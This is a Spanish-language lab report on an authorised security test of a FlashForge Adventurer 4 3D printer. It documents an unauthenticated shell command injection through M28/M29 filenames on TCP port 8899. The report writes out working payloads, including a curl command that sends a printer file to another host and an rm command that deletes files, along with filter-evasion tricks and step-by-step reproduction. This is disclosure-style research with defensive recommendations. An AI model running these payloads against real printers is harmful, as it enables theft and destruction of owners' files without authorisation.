# Adventurer 4: acceso a `/data` y descarga remota de archivos

Fecha de las pruebas: **2026-12-29**. Equipo objetivo: **FlashForge Adventurer 4 original**, firmware **v2.2.4**, IP `192.168.0.23`. Equipo de pruebas: `192.168.0.35` en la misma LAN `/24`. Pruebas realizadas con autorización del propietario y sin iniciar ninguna impresión.

Este documento registra la investigación completa: superficie de red, protocolo, análisis del firmware, vulnerabilidad encontrada, método que permitió descargar un archivo real, incidentes durante las pruebas y limitaciones. **La descarga aún no está integrada en AD4 Studio**; el método es una prueba de concepto de laboratorio.

## Resumen ejecutivo

- **No existe una descarga nativa de GX completo** por el protocolo de impresión de v2.2.4: `M661` solo lista rutas y `M662` solo entrega una miniatura BMP.
- Los únicos servicios TCP observados fueron **8899** (protocolo de comandos M/G) y **8080** (cámara MJPG-Streamer). **8989 no está abierto.** No se encontraron FTP, SSH, telnet, HTTP de gestión ni SMB.
- Se encontró una **inyección de comandos de shell en el nombre de archivo de `M28`/`M29`**. El firmware ejecuta `system("touch ...")` con la ruta sin escapar los metacaracteres de shell.
- La inyección se confirmó de forma inequívoca con un retardo de **8,11 s** producido por `sleep${IFS}8` durante `M29`.
- El firmware incluye **`curl` 7.55.1** utilizable desde la shell inyectada. Con `curl` se envió por HTTP el archivo real `/data/AD4_00_CONTROL.gx` al equipo de pruebas.
- Archivo recuperado: **14 926 bytes**, SHA-256 `39640ba23a44df18d05e8daba400857c2c0208566e2811b9ae945acd418becb6`. El BMP de `M662` para ese archivo (14 454 bytes) coincide exactamente con el contenido en el offset 58.
- El proceso `adventurer4-arm` (interfaz táctil y red) se colgó o reinició en varios intentos. Tras uno de los cuelgues la impresora perdió su configuración y pidió idioma de nuevo; el firmware siguió siendo v2.2.4 y los **94 archivos de `/data` se conservaron**. Al terminar, la impresora quedó en `READY`, sin trabajo activo.
- **Borrado remoto de archivos GX**: no hay comando nativo de eliminación en el protocolo TCP 8899, pero la misma inyección de `M28`/`M29` permite ejecutar `rm` desde la shell. Se verificó creando y borrando un archivo de prueba (`M661` pasó de 94 a 95 y volvió a 94), sin tocar los 94 archivos existentes ni iniciar impresión.

## Identificación y superficie de red

### Antes del primer reinicio

| Dato | Valor observado |
| --- | --- |
| Modelo | FlashForge Adventurer 4 |
| Firmware (`M115`) | `v2.2.4` |
| Nombre de máquina | `adv.gg0099` |
| Número de serie | `SNLLHB9600058` |
| MAC | `88:A9:A7:95:E7:8D` |
| Volumen | 220 × 200 × 250 mm |
| Archivos en `/data` | 94 (91 GX y 3 G-code) |

Tras el reinicio por un cuelgue, la configuración quedó restablecida: `Machine Name: Adventurer4`, `SN: 123456`. El firmware no cambió (`v2.2.4`) y los 94 archivos siguieron presentes.

### Puertos y servicios

- **TCP 8899**: servidor de comandos `ServerListener`/`NetworkServer`; sin autenticación observada.
- **TCP 8080**: cámara `MJPG-Streamer/0.2`; `OutputHttp::client_pthread` atiende la ruta sin filtrarla. Solo entrega vídeo, no archivos.
- **TCP 8989**: cerrado en v2.2.4.
- **TCP 1–65535**: no se encontraron otros servicios (sin FTP, SSH, telnet, HTTP de gestión ni SMB).
- **UDP**: descubrimiento multicast en `225.0.0.9` y broadcast en puertos `8899` y `19000`; `ffsdk::processSocket` responde a cualquier paquete UDP con `MulticastReply` de 0x8c bytes.

### Comandos aceptados por el servidor TCP (v2.2.4)

Según `ServerListener::cmdReceived`:

`G1`, `G28`, `G90-G92`; `M17`, `M18`, `M23-M29`, `M104-M108`, `M112`, `M114`, `M115`, `M119`, `M140`, `M144-M146`, `M601`, `M602`, `M610-M612`, `M650-M654`, `M661-M663`.

`M661` devuelve el listado de nombres. `M662` devuelve únicamente una imagen BMP de 14 454 bytes como previsualización; no incluye el G-code ni el GX. En las pruebas reales con dos archivos distintos, todas las respuestas `M662` terminaron exactamente al final del BMP.

## Análisis del firmware y vulnerabilidad

Se analizaron los paquetes oficiales de firmware **v2.2.4** y **v2.3.3**; el binario principal de v2.2.4, `adventurer4-arm`, contiene símbolos y se descompiló con Ghidra. El binario no se ejecutó en el equipo de pruebas.

### Flujo de `M28` y `M29`

1. `cmd_M28` acepta `~M28 <size> 0:/user/<nombre>` (regex `^\s*(\d+)\s+(0:/user/([^\n]+))`). El prefijo `0:/user/` se corresponde con `/data/`. El nombre admite espacios, `;`, `#`, `$`, `{}`, comillas, tabuladores y otros caracteres.
2. `dataReceived` escribe los bytes recibidos en el archivo crudo y, al alcanzar el tamaño esperado, hace `sync()` y marca el fin de la transferencia; no hay ACK por bloque.
3. `cmd_M29` compara `QFile::size()` con el tamaño esperado. Si coinciden, llama a `Config::updateFileModifyTime(QFile::fileName())`; si no, elimina el archivo con `QFile::remove()`.
4. `Config::updateFileModifyTime` ejecuta una orden equivalente a `system("touch -a -m -c -d <modifyTime> <ruta>")`. **Solo sustituye los espacios (0x20) por `\ `**; no escapa `;`, `$`, backticks, tabuladores ni otros metacaracteres de shell. El `<modifyTime>` procede del JSON de configuración (por ejemplo `202001010101.01`).

Consecuencias prácticas:

- Los espacios dentro del nombre **no** sirven como separadores de argumentos: `nc 192...` se convierte en el token literal `nc\ 192...` y falla con “command not found”. Hay que usar `${IFS}` o **tabuladores literales**.
- El nombre no puede contener `/` literales porque `QFile` los interpreta como directorios. Se pueden generar barras mediante `$(printf<TAB>\\57)` (dos barras invertidas reales en el nombre; el shell entrega `\57` a `printf`, que produce `/`).
- El nombre se antepone con `../tmp/...` para que `/data/../tmp/...` cree el archivo en `/tmp`, fuera del listado de `/data`.

### Bug adicional del protocolo

`NetworkServer` usa puerto `0x22c3` (8899), un buffer de 4096 bytes y una bandera de transferencia. En modo transferencia, si `recv` devuelve menos de 4096 bytes, el residuo se concatena en `asStack_50` y no se limpia después de `dataReceived`. Por eso un `~M29` posterior puede llegar precedido de bytes del payload y fallar en `parseCommand`. La combinación usada en la prueba (`M28 0` sin datos + `M29` en la misma conexión) evita ese residuo y permite procesar `M29`.

### Confirmación de ejecución remota de comandos

- **Control positivo**: un nombre ASCII normal permitió subir y finalizar con `M28 0` + `M29`; la impresora siguió respondiendo.
- **Prueba de shell**: el nombre `../tmp/px.gx;sleep${IFS}8;#` hizo que `M29` tardara **8,11 s** y luego respondiera a `M119`. Esto confirma ejecución de órdenes durante `M29`, con los privilegios del usuario del proceso (probablemente `root`; no se verificó explícitamente el UID).
- **Inventario de herramientas**: se usaron marcadores en `/data` para comprobar comandos. `curl` está disponible y funciona (`curl/7.55.1`). `wget` y `telnet` aparecen como comandos, pero `wget --version` falló. `nc` y `busybox nc` no existen.

## Descarga remota conseguida

Sin `nc`, se usó `curl` desde la shell inyectada. El servidor HTTP de pruebas escuchaba en `192.168.0.35:80`; la impresora realizó un `POST` saliente con el contenido binario del GX.

Nombre de archivo enviado en el `M28` (el `<TAB>` representa un tabulador literal; `\\57` son dos barras invertidas reales):

```text
../tmp/ec.gx;S=$(printf<TAB>\\57);curl<TAB>--data-binary<TAB>@${S}data${S}AD4_00_CONTROL.gx<TAB>http:${S}${S}192.168.0.35;#
```

Comando completo sobre TCP 8899:

```text
~M28 0 0:/user/../tmp/ec.gx;S=$(printf<TAB>\\57);curl<TAB>--data-binary<TAB>@${S}data${S}AD4_00_CONTROL.gx<TAB>http:${S}${S}192.168.0.35;#
~M29
```

Notas del payload:

- `S=$(printf<TAB>\\57)` define `S` como `/`; no se puede escribir `/` literal en el nombre.
- `${S}data${S}AD4_00_CONTROL.gx` forma `/data/AD4_00_CONTROL.gx`.
- `${S}${S}192.168.0.35` forma `//192.168.0.35`. Sin llaves, `$S$S192...` se interpreta como `$S` + `$S192` y rompe la URL.
- Los tabuladores actúan como separadores de shell y no son escapados por el firmware. Habría que cuidar que el editor o el cliente no los convierta en espacios.
- El nombre efectivo del basename debe caber en el límite de 255 bytes del sistema de archivos; el usado en la prueba mide 100 bytes.

### Resultado y verificación

El `POST` fue recibido y el archivo se guardó localmente en `/tmp/exfil_AD4_00_CONTROL.gx` (no se versiona el binario en el repositorio):

| Comprobación | Valor |
| --- | --- |
| Origen | `/data/AD4_00_CONTROL.gx` |
| Tamaño recibido | 14 926 bytes |
| SHA-256 | `39640ba23a44df18d05e8daba400857c2c0208566e2811b9ae945acd418becb6` |
| Cabecera | `xgcode 1.0` |
| BMP de `M662` para el mismo archivo | 14 454 bytes, contenido idéntico dentro del archivo recibido en el offset 58 |

La coincidencia byte a byte del BMP de la impresora con un segmento del archivo descargado confirma que lo recibido es el archivo real de la impresora, no una reconstrucción ni una copia local del servidor.

## Borrado remoto de archivos GX

### Sin comando nativo por red

`ServerListener::cmdReceived` de v2.2.4 implementa los comandos `M23-M29`, `M661-M663` y los demás comandos M/G de control; no existe un `M30` ni otro comando nativo de borrado en el protocolo TCP 8899. El puerto 8080 es solo la cámara. La pantalla local sí contiene `BuildFileManage::on_deleteFile_clicked()`, `CFileManager::deleteFile()` y `ffsdk::FileManager::remove()`, pero no se localizó un llamador remoto de `CFileManager::deleteFile()`.

### Borrado remoto mediante `M28`/`M29` + `rm`

La inyección de comandos del nombre de archivo permite ejecutar `rm` durante `M29`, con las mismas restricciones descritas para la descarga (sin `/` literales, usar tabuladores o `${IFS}` como separadores y mantener el basename en el límite de 255 bytes).

Prueba realizada sobre un archivo propio de verificación, nunca sobre los archivos del usuario:

1. Se creó `/data/del_verify_20261229.gx` vacío con `~M28 0 0:/user/del_verify_20261229.gx` y `~M29`. `M661` pasó de **94 a 95 archivos**.
2. Se envió el nombre en `/tmp`:

```text
../tmp/delx.gx;S=$(printf<TAB>\\57);rm<TAB>-f<TAB>${S}data${S}del_verify_20261229.gx;#
```

3. `M29` respondió `Done saving file. ok` en unos 0,1 s.
4. `M119` siguió en `READY` con `CurrentFile:` vacío.
5. `M661` volvió a **94 archivos**; el archivo de prueba desapareció. Los otros 94 archivos no se modificaron.

Conclusión: **sí se pueden borrar archivos GX de la impresora por red**, pero solo mediante la ejecución de comandos de la inyección `M28`/`M29`; no hay una API nativa de borrado. Es una operación destructiva y cualquier integración debe exigir autenticación, confirmación explícita y validación estricta de la ruta. Queda pendiente probar nombres reales con espacios y caracteres especiales y limpiar restos temporales en `/tmp` de la impresora.

## Otras vías investigadas

- **Descarga nativa por red en 2.2.4**: no encontrada. `M661`/`M662` no devuelven el archivo completo y no se localizó FTP, SMB, HTTP de gestión ni otro puerto de archivos.
- **Firmware oficial**: existe una versión oficial posterior, **v2.3.3-3.33**, en el canal japonés de FlashForge. No se actualizó la impresora ni se verificó si corrige la inyección o añade descarga.
- **Copia por USB**: el manual japonés de la Adventurer 4 documenta la función «Copiar» para transferir desde la memoria interna a un USB y viceversa. En el firmware 2.2.4 se confirman las rutinas `on_copyFile_clicked()`, `fileManagerCopyFile()` y `pthreadTFDiskCopyAllFile()`. Esta vía es local (requiere pendrive) y no se probó físicamente.

## Incidentes y estado final

- Varias pruebas con nombres no estándar (`busybox nc`, `nc`, nombres con sufijos shell) hicieron que el proceso `adventurer4-arm` dejara de atender la red (8899/8080 en `Connection refused`) y, en dos ocasiones, la pantalla táctil se quedara negra. El propietario reinició la impresora para recuperar el servicio.
- Tras el primer reinicio se perdió la configuración (idioma, nombre y número de serie pasaron a valores por defecto: `Adventurer4` / `123456`). No se perdió ninguno de los 94 archivos de `/data`. Un reinicio posterior no pidió idioma. En una comprobación intermedia `M119` mostró `PAUSED` sin archivo actual y temperaturas objetivo en cero; al terminar las pruebas quedó `READY`.
- Se eliminaron los marcadores de prueba de `/data` y la regla temporal de UFW del puerto 45678 usada en intentos iniciales. Quedan restos de scripts en `/tmp` de la impresora y el script de exfiltración local `/tmp/ad4_exfil_final.py`, que no forma parte de este cambio.
- **No se envió `M23`/`M24` ni se inició ninguna impresión.** No se actualizó el firmware.

## Riesgos y recomendaciones

- No exponer los puertos **8899** ni **8080** a Internet; mantener la impresora en una LAN aislada o VLAN restringida.
- Tratar cualquier nombre de archivo que se envíe a la impresora como entrada no confiable. Una futura integración de descarga/gestión remota debería evitar la inyección en el servidor o actualizar el firmware si hay corrección oficial.
- Restringir las salidas de la impresora: el firmware tiene `curl`, `wget` y `telnet`, y puede iniciar conexiones salientes cuando se ejecuta una orden inyectada.
 - Hasta disponer de una operación de descarga verificada, no ofrecer un botón de descarga de GX en AD4 Studio que dependa de esta inyección; documentar esta prueba como PoC de laboratorio y no como API estable.
 - El borrado remoto mediante `rm` requiere la misma inyección y es destructivo: no exponerlo sin autenticación, confirmación y lista blanca de rutas; no ejecutarlo mientras haya una impresión en curso.

## Acceso al MCU y control avanzado de ventiladores

La aplicación Linux de la impresora se comunica con el **MCU HC32F460** por `/dev/ttyS1` mediante `SerialObject`/`serialCheckCode`. El firmware del MCU tiene su propio intérprete de comandos, separado del servidor TCP de la aplicación.

- El parser del MCU contempla valores PWM para los ventiladores:
  - **Ventilador de capa**: `M106 S0-255` y `M107`.
  - **Ventilador de caja**: `M651 P0-100` y `M652`.
- El servidor TCP de la aplicación **no reenvía el valor recibido**: `cmd_M106` envía siempre `M106 S255` y `cmd_M651` envía siempre `M651 P100`. Por red solo se confirmó encender y apagar; el control de velocidad/RPM por LAN no está confirmado en v2.2.4.
- No existe un puente genérico de G-code arbitrario por TCP 8899: los comandos están en una lista cerrada. Algunos manejadores reenvían parámetros (`G92`, `M653`, `M654`), pero `M653`/`M654` solo activan o desactivan un GPIO del MCU y no permiten inyectar comandos avanzados.
- El **RCE de `M28`/`M29`** permite obtener una shell en la placa Linux y, en principio, escribir directamente en `/dev/ttyS1` para usar los comandos PWM del MCU. La vía está identificada, pero **no se probó la escritura concurrente** ni se desarrolló ningún comando nuevo; la aplicación ya mantiene abierto el puerto serie y las respuestas podrían mezclarse.
- El **ventilador del hotend** no aparece como comando independiente en el parser del MCU ni en el firmware de aplicación. Las rutinas térmicas de la aplicación solo envían `M105`, `M104 S...` y `M140 S...`; no se encontró `M109` ni una orden de ventilador condicionada por la temperatura del hotend. Su activación parece gestionarla internamente el firmware térmico del MCU.
- `M144`, `M145` y `M146` corresponden a iluminación, no a ventiladores. No se localizaron canales adicionales para el ventilador de electrónica/fuente.
- Estado al cerrar esta investigación: impresora en `READY`, sin impresión iniciada, ventiladores de capa y caja apagados. No se enviaron comandos nuevos durante la documentación.

## Reproducción resumida

1. Confirmar que la impresora está en `READY` y sin trabajo activo.
2. Levantar un servidor HTTP de pruebas en el equipo controlado (por ejemplo, `192.168.0.35:80`) que acepte `POST` y guarde el cuerpo.
3. Enviar por TCP 8899 el `~M28` del ejemplo, con tabuladores literales y el nombre de archivo objetivo generado con `printf`; esperar `ok`.
4. Enviar `~M29` y esperar la petición HTTP entrante; cerrar la conexión.
5. Verificar tamaño, SHA-256, cabecera `xgcode` y comparar el BMP obtenido por `M662` con el contenido recibido.
